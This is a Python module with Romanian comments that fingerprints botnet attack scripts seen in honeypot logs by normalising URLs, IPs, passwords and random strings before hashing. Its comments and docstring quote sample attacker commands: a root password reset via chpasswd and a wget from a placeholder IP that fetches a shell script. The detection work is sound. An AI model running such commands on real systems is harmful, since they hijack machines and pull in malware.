# fingerprint.py - amprenta unui script de atac: aceleasi comenzi, in aceeasi ordine -> acelasi hash.
#
# Ideea DShield: botii aceluiasi botnet ruleaza acelasi script. Dar un hash pe textul brut nu
# se potriveste: fiecare bot descarca de pe alt server si pune alta parola noua
# ("echo root:Xk29aLq0 | chpasswd"). Deci intai NORMALIZAM partile care se schimba:
#   adrese (http://...)        -> <url>
#   IP-uri (1.2.3.4:80)        -> <ip>
#   user:parola, "parola"      -> <cred> (doar in comenzile cu passwd / chpasswd)
#   siruri la intamplare       -> <rnd> (litere + cifre, minim 8: 345gs5662d34, a8f3k29x)
# si abia apoi facem hash-ul. Numele scurte de fisiere (mirai.arm7) raman: ele deosebesc botnet-urile.
# Regex-urile merg liniar si pe 100 KB de text ales de atacator (vezi test_attacker_text_cannot_slow_us).

import hashlib
import re

from filters import same_spacing, unobfuscate

MIN_SCRIPT_COMMANDS = 3   # 1-2 comenzi ("uname -a") le ruleaza toata lumea: nu fac un script

URL = re.compile(r"(?:https?|ftp|tftp)://[^\s'\"`;|&<>()]+")
IPV4 = re.compile(r"\b\d{1,3}(?:\.\d{1,3}){3}(?::\d{1,5})?\b")
QUOTED = re.compile(r"\"[^\"]*\"|'[^']*'")
CREDENTIALS = re.compile(r"(?<![\w.-])[\w.-]+:\S+")   # doar de la inceputul cuvantului
RANDOM = re.compile(r"\b(?=[a-z0-9]*\d)(?=[a-z0-9]*[a-z])[a-z0-9]{8,}\b")


def normalize(command):
    """'cd /tmp; wget http://1.2.3.4/x.sh' -> 'cd /tmp; wget <url>'"""
    has_password = "passwd" in command.lower()
    if has_password:
        command = QUOTED.sub(" <cred> ", command)   # inainte ca unobfuscate sa stearga ghilimelele
    text = same_spacing(unobfuscate(command))
    text = URL.sub("<url>", text)
    text = IPV4.sub("<ip>", text)
    if has_password:
        text = CREDENTIALS.sub("<cred>", text)
    return RANDOM.sub("<rnd>", text)


def script_hash(commands):
    """Hash-ul secventei de comenzi normalizate (16 caractere hex), sau None daca sunt prea putine."""
    if len(commands) < MIN_SCRIPT_COMMANDS:
        return None
    text = "\n".join(normalize(command) for command in commands)
    return hashlib.sha256(text.encode("utf-8")).hexdigest()[:16]
